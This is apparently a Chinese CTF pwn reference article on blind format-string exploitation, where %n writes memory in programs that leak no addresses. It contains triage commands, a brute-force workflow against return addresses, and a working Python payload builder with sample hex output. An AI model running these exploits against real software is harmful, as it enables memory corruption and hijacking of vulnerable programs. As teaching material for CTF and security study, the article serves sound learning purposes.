---
title: 盲打格式化字符串（无泄漏下的 %n 写内存）
categories: ["pwn"]
topics: ["fmtstr", "blind write", "%n", "stack argument window", "partial overwrite"]
signals: ["printf", "%p", "%n", "fmtstr", "checksec", "relro", "argv"]
load_when: 遇到用户缓冲区被直接当 printf 格式串使用、且程序不提供任何地址泄漏时加载本文。
---

# 盲打格式化字符串：无泄漏下的 %n 写内存

> **适用版本**：glibc 2.23–2.39 / x86-64 SysV ABI 与 i386 cdecl（具体行为需实测）
> **最后更新**：2026-12-04
> **覆盖**：%n 家族写入宽度、位置参数与栈参数窗口、%s 任意读、无泄漏逐字节盲写、单次 printf 多写与 \x00 截断
> **参考**：见文末「参考来源」（7 条外部链接，访问于 2026-12-04）

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：反汇编里出现 `printf(buf)`、`fprintf(stdout, buf)`、`snprintf(dst, len, buf)`、`vprintf(buf)` 这类把用户缓冲区**直接当格式串**传入的调用，同时程序启动后不打印任何堆/栈/PIE/libc 地址。此时战场不是"泄漏 libc"，而是"用 `%n` 把已知的固定地址（非 PIE 的 .bss/.got，或爆破出来的栈地址）写成需要的值"。

**5 分钟命令清单**（bash）：

```bash
# 1) 文件类型与保护
file ./chall; checksec --file=./chall
# 2) PIE / RELRO / BIND_NOW / NX
readelf -hW ./chall | grep -E 'Class|Machine|Type'
readelf -lW ./chall | grep -E 'GNU_RELRO|GNU_STACK'
readelf -dW ./chall | grep -E 'BIND_NOW|FLAGS|NEEDED'
# 3) 确认是 printf(buf) 而非 printf("%s", buf)
objdump -d ./chall | grep -nE '<(printf|fprintf|snprintf|vprintf)@plt>'
# 4) 30 秒探针：到底有没有泄漏
printf 'AAAA%%p.%%p.%%p.%%p.%%p.%%p.%%p.%%p\n' | ./chall
# 5) 崩溃/存活 oracle 基线
printf '%%7$n\n' | ./chall; echo "exit=$?"
```

其中第 5 步只能给一个基线（需实测）：`%7$n` 若指向合法可写内存则进程正常退出，若指向野指针则 `exit=139`（SIGSEGV）。这个"崩/不崩"信号就是盲打时唯一可靠的 oracle。

**现象 → 推断**：

| 现象 | 推断 |
| --- | --- |
| 输入 `%p` 原样回显 `%p` | 走的是 `puts`/`printf("%s")`，没有格式化原语，换方向 |
| 输入 `%p` 输出 `0x7f...` / `0x55...` | 栈上有可用泄漏，先走常规泄漏路线，不必盲打 |
| 输入 `AAAA%p` 看到 `0x41414141` | payload 起点位置参数可定位，直接算下标 |
| 输出毫无变化、只在特定输入下崩溃 | 盲打：用崩溃/存活（或程序后续行为）做 oracle |
| 提示 `*** %n in writable segment detected ***` | glibc ≥2.30 + `_FORTIFY_SOURCE`，`%n` 被拦（需实测） |
| 完整 RELRO + 无可写 GOT | 只能打栈上返回地址、`.bss` 上的全局函数指针/标志位 |
| `%s` 立刻段错误 | 该位置参数槽不是合法指针，或地址未映射 |
| 输出在第 4 个字节后突然截断 | payload 里的 `\x00` 被 C 字符串函数截断 |

## 核心知识点

### %n 家族：写入宽度与计数语义

- `%n` 写 4 字节 `int`，`%hn` 写 2 字节 `unsigned short`，`%hhn` 写 1 字节 `unsigned char`，`%ln` 写 8 字节 `long`（64 位）。
- 写入值 = **到该指示符为止 printf 已输出的字符总数**（含前面所有 `%<n>c` 的填充）。`%hn` 取 mod `0x10000`，`%hhn` 取 mod `0x100`。
- 语义（需实测）：`printf("%5c%hn", 'A', &x)` 之后 `x` 的低 2 字节应为 5；写入的是累计输出字符数，不是宽度参数本身。
- 4 字节 `%n` 要写 `0xdeadbeef` 必须真的输出 3 735 928 559 个字符，从 socket 上不可行（仅推测：本地重定向到 `/dev/null` 也要数十秒到分钟级）。因此实战几乎只用 `%hn` 与 `%hhn`。
- glibc ≥2.30 起，当二进制以 `_FORTIFY_SOURCE` 编译且目标是可写段时，`%n` 触发 `*** %n in writable segment detected ***` 并 `abort()`（需实测）。CTF 二进制多数不带 FORTIFY，若带则改走"不需要 %n"的路线。

### 位置参数与栈参数窗口

- x86-64 SysV：格式串本身在 `rdi`；变参位置 **1–5** 依次是 `rsi/rdx/rcx/r8/r9`，**位置 6 起**落在调用者栈上的溢出参数区，每格 8 字节。
- 推论：payload 开头的第一个 8 字节就是 `%6$p`，第二个 8 字节是 `%7$p`。用 `AAAA%6$p` 试探即可确认起点。
- 起点位置随调用深度变化，常见 6–10；必须实测，不要照抄。
- 关键陷阱：`%<k>$hn` 里的 k 是**位置参数下标**，不是字节偏移。64 位下每格 8 字节，所以两个目标地址必须各占一格（`p64(addr1)+p64(addr2)`，配 `%6$hn`/`%7$hn`）；32 位 cdecl 每格 4 字节，`p32+p32` 挤两格，且格式串本身通常算位置 1，计数起点会差 1。
- 需实测：把 payload 从栈顶溢出区写下去时，`%6$p` 通常就等于 payload 前 8 字节；换 32 位编译后同一 payload 的命中下标会整体前移 1（以目标二进制实测为准）。

### %s 任意地址读，以及用程序自身输出当 oracle

- `%<k>$s` 把位置 k 槽里的 8 字节当作 `char*` 解引用并打印到 NUL 为止。
- 有非 PIE 的固定地址时，`p64(0x404060) + "%6$s"` 就能读任意已知地址（.bss/.got/栈上的指针数组）。读 GOT 里的 `printf` 条目即可拿 libc base（需实测：若前几字节含 `\x00` 会读不到，改用 `%8$s` 偏移读）。
- 无任何输出时，`%s` 退化成布尔探针：地址已映射 → 不崩；未映射 → SIGSEGV。用它验证"我猜的栈地址是否有效"。
- 程序自身的输出（"wrong"、"ok"、next prompt、flag 行）是盲打下最强的 oracle，优先级高于崩溃与否——崩溃只说明写坏了，不崩不等于写对了。

### 无泄漏时的逐字节盲写

通用套路（思路需实测：偏移与落点必须按目标二进制确认）：

1. 目标优先级：**`.bss` 上的全局函数指针/标志位（无 PIE 时地址固定，一次成功）** > 栈上返回地址（要爆破，成功率 1/256 起） > `__malloc_hook` 类。
2. 改返回地址时只用 `%hhn`，一次改 1 个字节，payload = `p64(ret_addr) + "%<n>c%<k>$hhn"`，n = 想要的字节值。
3. 因为不知道栈地址，先爆破"返回地址所在的位置参数下标"：k 从 1 试到 ~200，只有命中的 k 才会出现"不崩且行为改变"。
4. 需要一个"部分覆盖后仍能继续执行"的落点：函数入口、另一分支、或 `main` 重入。落点命中后程序会打印不同内容，这就是 oracle。
5. 概率账：改 1 字节 1/256，若已知低 4 位对齐则 1/16；改 2 字节 1/65536，实际不做。仅推测：部分题目 `personality(ADDR_NO_RANDOMIZE)` 或容器内 ASLR 关闭，可一次命中。

### 单次 printf 多写、回绕、字节序与 \x00 截断

- 一条格式串可串多个 `%<n>c%<k>$hn`：按目标值**升序**排列，每段填充量 = 与上一段的差值，最后一段的累计字符数 = 最大值。升序排列天然规避回绕。
- 回绕校验：若后写的值 < 前写的值，必须用 `val + 0x10000 - written` 作填充，写完后实际值仍是 `val`（mod `0x10000`）。构造时一定断言 `(written + delta) % 0x10000 == val`。
- 字节序：小端，低地址存低字节，所以 `0xdeadbeef` 写到 `0x404060` 时 `0xbeef` → `0x404060`，`0xdead` → `0x404062`。
- `\x00` 截断（最容易翻车）：`p64(0x404060)` 是 `60 40 40 00 00 00 00 00`，含 5 个 `\x00`。若输入经过 `strcpy`/`strcat`/`scanf("%s")` 或程序用 `printf("%s", buf)` 转发，payload 在第 4 个字节就被截断。对策：
  - 程序用 `read(0, buf, n)` 原样收字节 → 按原样发送即可（需实测目标是否真用 `read`）；
  - 否则把**地址全部挪到格式串尾部**，`\x00` 只截断尾部无用字节，位置参数下标随之改变；
  - 发送前先 `payload.hex()` 检查 `00` 的位置，再决定是否重排。

## 攻击链与解题流程

### Step 1

**目的**：确认"用户输入 = 格式串"，并记录 PIE / RELRO / `%n` 可用性。

**命令**：

```bash
checksec --file=./chall
objdump -d ./chall | grep -nE '<(printf|snprintf|syslog)@plt>' -B2
printf 'AAAA%%p.%%p.%%p.%%p.%%p.%%p\n' | ./chall
```

**前提**：能本地运行，且有一个可交互的输入点。

**失败分支**：若调用是 `printf("%s", buf)` 或输入被 `snprintf` 限制长度且无 `%n` 可达 → 无 fmtstr，转其它漏洞；若 `%n` 被 FORTIFY 拦截 → 改用 `%s` 读 + 其它写原语。

### Step 2

**目的**：建立 oracle——把"程序输出/退出码/是否崩"变成可测量的信号。

**命令**：

```bash
printf '%%7$n\n' | ./chall; echo "exit=$?"
for i in $(seq 1 20); do printf '%%%d$p\n' "$i" | ./chall | head -1; done
```

**前提**：有非 PIE 的可写地址可试点写，或至少能观察崩溃。

**失败分支**：若程序在 fork 的子进程里处理输入（常见），父进程不崩，需抓子进程的退出码（`wait4`/socket 关闭）而不是主进程返回码。

### Step 3

**目的**：定位 payload 起点位置参数下标，算出每个要写的地址占哪一格。

**命令**：

```bash
printf 'AAAA%%6$p.%%7$p.%%8$p\n' | ./chall
printf 'AAAA%%6$x.%%7$x\n' | ./chall      # 有泄漏时更直观
```

**前提**：至少能观察到回显；纯 blind 时改为用 `%<k>$n` 的崩/不崩逐 k 试。

**失败分支**：全部 k 都不命中 → 输入不在栈上（可能在 .bss 缓冲区），此时位置参数起点由缓冲区地址决定，需先用 `%s` 探针确认缓冲区所在页可写。

### Step 4

**目的**：按目标值与字节序构造单次多写 payload，并做回绕校验。

**命令**：

```bash
python3 build_fmt.py | tee payload.txt
(python3 -c 'import sys;sys.stdout.buffer.write(open("payload.bin","rb").read())'; cat) | ./chall
```

**前提**：目标地址已知且可写（非 PIE .bss/.got，或已爆破的栈地址）。

**失败分支**：如果程序只收一行且遇到 `\x00` 截断 → 把地址移到尾部重算下标；如果目标值需要 `%n` 且被 FORTIFY 拦 → 换 `%hn`/`%hhn` 分两段/四段写。

### Step 5

**目的**：稳定化——循环重试、收集 flag、把一次性成功变成可复现脚本。

**命令**：

```bash
for t in $(seq 1 300); do
  (cat payload.bin; sleep 0.2) | ./chall | grep -aE 'flag\{|shell|/bin/sh' && break
done
```

**前提**：Step 4 已能确定性打中（写死地址），或已接受爆破概率。

**失败分支**：命中率远低于理论值 → 检查是否被 `\x00` 截断、位置参数下标是否在 `read` 长度限制内、以及 payload 是否跨了 8 字节槽边界。

## 常见变体与绕过

| 变体 | 特征 | 处理方式 |
| --- | --- | --- |
| 仅 `%hhn` 可用 | 目标只接受 1 字节写或需要精确单字节 | 逐字节写，每字节一条 `%<n>c%<k>$hhn`，四条一组 |
| `%n` 被 FORTIFY 拦截 | `%n in writable segment detected` | 改打只读段之外的原语：`%s` 读泄漏 + 其它写；或换栈上溢出 |
| 有 `fork` 循环 | 每次连接都是新子进程 | 爆破友好：崩了只死子进程，父进程继续 accept |
| 栈地址未知 | 完全 blind | 先爆破位置参数下标，再爆破 1 字节返回地址 |
| 目标在 .bss | 无 PIE 时地址固定 | 一次写全局函数指针/标志位，成功率 100%，优先选 |
| 输出被完全关闭 | 只有退出码/连接状态 | 用"连接是否立刻断开"当 oracle，降低每轮信息量，改用二分/分组试 |
| 需要读 libc 版本 | `%s` 读 GOT 前几字节含 `\x00` | 改读 `GOT+2` 或读栈上 `environ`/`__libc_start_main` 相关指针 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/来源 | 用途 |
| --- | --- | --- |
| python3 | 3.8+，仅标准库 `struct` | 构造并校验 payload（本文脚本零依赖） |
| pwntools | 4.10+ | `p64/p32`、`fmtstr_payload`、`remote` 爆破循环 |
| checksec | pwntools 自带 | PIE/RELRO/NX/FORTIFY 一览 |
| gdb + pwndbg | 2023+ | 看 `%6$p` 对应的栈槽、确认返回地址位置 |
| ROPgadget | 7.x | 找部分覆盖后的落点 gadget（需实测） |
| one_gadget | 1.9+ | 覆盖返回地址后的落点（仅推测，需按 libc 版本实测） |

### 最小可复现示例

纯标准库脚本：目标 `0x404060`、期望值 `0xdeadbeef`、参数起始下标 6，自动拆成 2 字节写入、按值升序排布、做回绕断言。

```python
#!/usr/bin/env python3
import struct

TARGET = 0x404060     # 目标地址（非 PIE 的 .bss 示例）
VALUE  = 0xDEADBEEF   # 期望写入的值
START  = 6            # payload 首 8 字节对应的位置参数下标
SUFFIX = {1: "hhn", 2: "hn", 4: "n"}   # 1/2/4 字节写入

def build(target, value, start, width=2, slot=8):
    unit = 1 << (8 * width)
    # 按字节序切块：低地址 -> 低位
    chunks = [(target + i, (value >> (8 * i)) & (unit - 1))
              for i in range(0, 4, width)]
    order = sorted(range(len(chunks)), key=lambda i: chunks[i][1])  # 升序规避回绕
    addrs, idx = b"", {}
    for i in order:
        addrs += b"\x00" * ((slot - len(addrs) % slot) % slot)      # 对齐到 8 字节槽
        idx[i] = start + len(addrs) // slot
        addrs += struct.pack("<Q", chunks[i][0])
    body, written, segs, printed = b"", 0, [], 0
    for i in order:
        val = chunks[i][1]
        delta = (val - written) % unit          # 回绕时的填充量
        if delta:
            body += ("%%%dc" % delta).encode()  # %<n>c 填充 delta 个字符
            printed += delta
        body += ("%%%d$%s" % (idx[i], SUFFIX[width])).encode()
        assert (written + delta) % unit == val, "wrap check failed"
        segs.append((idx[i], val, delta))
        written = (written + delta) % unit
    return addrs + body, segs, printed

payload, segs, total = build(TARGET, VALUE, START, width=2)
print("width=2 suffix=%%hn args=%d..%d" % (START, START + 1))
print("payload_len=%d" % len(payload))
print("payload_hex=%s" % payload.hex())
print("payload_repr=%r" % payload)
cum = 0
for i, (k, v, d) in enumerate(segs):
    cum += d
    print("write[%d] arg=%d value=0x%04x chars=+%d cumulative=0x%04x"
          % (i, k, v, d, cum))
print("total_printed=%d (0x%x)" % (total, total))
print("rebuilt=0x%08x" % (segs[0][1] | (segs[1][1] << 16)))
```

```
# 期望输出:（本地 CPython 3.12.6 实测，即上面脚本的 stdout，逐字一致）
width=2 suffix=%hn args=6..7
payload_len=39
payload_hex=6040400000000000624040000000000025343838373963253624686e253831323663253724686e
payload_repr=b'`@@\x00\x00\x00\x00\x00b@@\x00\x00\x00\x00\x00%48879c%6$hn%8126c%7$hn'
write[0] arg=6 value=0xbeef chars=+48879 cumulative=0xbeef
write[1] arg=7 value=0xdead chars=+8126 cumulative=0xdead
total_printed=57005 (0xdead)
rebuilt=0xdeadbeef
```

读法：`%48879c` 打印 48879 个字符（=0xbeef），`%6$hn` 写 `0x404060`；`%8126c` 再补 8126 个（累计 57005=0xdead），`%7$hn` 写 `0x404062`。注意 `payload_repr` 里的 5 个 `\x00`——这正是上面说的截断陷阱，程序若用 `read` 就能原样吃下，否则要把地址挪到尾部。

```bash
# 发送（保留原始字节，禁止走 echo/printf 文本模式）
python3 -c 'import sys;sys.stdout.buffer.write(bytes.fromhex("6040400000000000624040000000000025343838373963253624686e253831323663253724686e"))' \
  | ./chall
# 校验：断点看 0x404060
gdb -q ./chall -ex 'b *main' -ex 'run' -ex 'x/1xg 0x404060' -ex 'c'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 64 位下用 `p32+p32` 拼两个地址 | `%7$hn` 写到错误地址，程序静默不崩 | `gdb` 里 `x/2gx $rsp+0x??` 确认每格 8 字节，改 `p64` |
| 位置参数下标按字节偏移算 | payload 里第 2 个地址命中了同一个槽 | 用 `%6$p`/`%7$p` 逐格验证，下标 = 起点 + 槽序号 |
| 按降序写导致回绕 | 高半写成了 `0xdead-0xbeef+...` 之类错值 | 断言 `(written+delta)%0x10000 == val`，打印 `cumulative` |
| 忘算 `%<n>c` 之前的输出 | 最终值是 `n` 而非累计值 | 看脚本 `cumulative` 列，最后一行必须等于目标最高半字 |
| payload 被 `\x00` 截断 | `%hn` 之前的地址全丢，程序只打印格式串 | `payload.hex()` 查 `00` 位置；改用 `read` 或把地址放尾部 |
| 假设 ASLR 关闭 | 本机成功、远程全崩 | 远程连跑 3 次看返回地址低字节是否变化 |
| 忘了 FORTIFY | `%n in writable segment detected` 直接 abort | `checksec` 看 FORTIFY；测一条 `%7$n` 看是否 abort |
| 在 fork 子进程里试写 | 主进程返回码永远是 0 | 抓子进程退出码或看 socket 是否被关闭 |
| 只验证"没崩"就认为打中 | 写到了无关可写页，行为没变 | 必须同时验证目标行为改变（输出/flag/新 shell） |

## 进阶方向

- **把 blind 变 non-blind**：用 `%s` 读 `environ` 或 `.bss` 上的指针数组，先把栈地址泄漏出来，再退回常规 fmtstr 利用（优先尝试，成本最低）。
- **部分覆盖返回地址**：只改低 1–2 字节，把返回地址指向 `main` 重入或另一个分支，配合 fork 循环做高概率爆破（需实测落点）。
- **`.bss` 函数指针劫持**：无 PIE 时把 `__free_hook` 之外的全局回调/结构体函数指针写成 `system`/`one_gadget`，一次成功，无需爆破。
- **`%hhn` 四段写**：当目标值四字节都不同且必须一次写完时，用四条 `%<n>c%<k>$hhn`，注意每段 mod 0x100 的回绕。
- **长度受限下的压缩**：地址放尾部 + 复用同一个下标 + 用 `%<n>c` 的最小表示，把 payload 压到 64 字节内。
- **FORTIFY 下的替代原语**：`%s` 任意读配合栈上已有的写原语（如 `strcpy` 越界），或转向 heap/ROP。
- **自动化**：把 `build()` 包成 `pwntools` 脚本，`for k in range(1,200)` 爆破下标，用超时/断连做 oracle，记录命中率。

## 参考来源

- [CTF Wiki — 格式化字符串漏洞利用](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/fmtstr-exploit/) — `%n` 写、多写排布与回绕的经典讲法
- [CTF Wiki — 格式化字符串漏洞简介](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/fmtstr-intro/) — 参数窗口与泄漏基础
- [pwntools 文档 — fmtstr 模块](https://docs.pwntools.com/en/stable/fmtstr.html) — `fmtstr_payload` 的 offset/write_size 语义
- [pwntools 仓库](https://github.com/Gallopsled/pwntools) — `fmtstr_payload` 与爆破脚本参考实现
- [man 7 printf / man 3 printf](https://man7.org/linux/man-pages/man3/printf.3.html) — `%n`/`%hn`/`%hhn` 的官方语义
- [OWASP — Format String Attack](https://owasp.org/www-community/attacks/Format_string_attack) — 成因与影响面
- [scut/team-teso — Exploiting Format String Vulnerabilities](https://cs155.stanford.edu/papers/formatstring-1.2.pdf) — 盲打与逐字节写入的原始论文

访问于 2026-12-04
